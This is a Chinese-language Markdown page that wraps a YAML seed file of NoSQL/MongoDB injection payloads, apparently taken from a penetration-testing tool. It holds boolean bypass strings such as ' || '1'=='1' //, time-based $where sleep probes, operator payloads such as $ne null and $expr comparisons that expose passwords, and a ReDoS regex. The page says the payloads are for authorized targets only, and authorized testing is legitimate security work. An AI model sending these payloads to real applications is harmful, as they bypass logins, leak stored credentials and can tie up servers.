# NoSQL 注入载荷

MongoDB/NoSQL 布尔、操作符与 JavaScript 表达式载荷。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# NoSQLi payload expansion: more operators, expression/$expr, text search
seeds:
  nosqli:
    boolean:
      - raw: "' || '1'=='1' //"
        ctx: ["string"]
      - raw: "' || 1==1 //"
        ctx: ["string"]
      - raw: "admin' || '1'=='1' //"
        ctx: ["string"]
      - raw: "' && this.password.match(/.*/) //"
        ctx: ["string"]
    where_time:
      - raw: "'; if (1==1) { sleep(3000); } //"
        threshold: 2.5
        ctx: ["string"]
    json:
      - raw: '{"$expr": {"$eq": ["1", "$$ROOT.password"]}}'
        type: "json"
        ctx: ["json"]
      - raw: '{"$expr": {"$gt": [1, 0]}}'
        type: "json"
        ctx: ["json"]
      - raw: '{"$expr": {"$ne": ["", "$$ROOT.username"]}}'
        type: "json"
        ctx: ["json"]
      - raw: '{"$text": {"$search": "admin"}}'
        type: "json"
        ctx: ["json"]
      - raw: '{"$jsonSchema": {"required": ["__proto__"]}}'
        type: "json"
        ctx: ["json"]
      - raw: '{"$where": "sleep(5000)"}'
        type: "json_time"
        ctx: ["json"]
      - raw: '{"$regex": "^(?=.*a)(?=.*b)(?=.*c)(?=.*d)(?=.*e)(?=.*f)(?=.*g)(?=.*h)(?=.*i)(?=.*j).*$"}'
        type: "redos"
        ctx: ["json"]
      - raw: '{"$ne": null}'
        type: "json"
        ctx: ["json"]
      - raw: '{"$in": [""]}'
        type: "json"
        ctx: ["json"]
      - raw: '{"$exists": true}'
        type: "json"
        ctx: ["json"]
      - raw: '{"$or": [{"a": {"$ne": 1}}, {"b": 1}]}'
        type: "json"
        ctx: ["json"]
      - raw: '{"$and": [{"a": {"$ne": 1}}, {"b": 1}]}'
        type: "json"
        ctx: ["json"]
```

整理自 aimy-skill 的 `payload_seeds/nosql.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
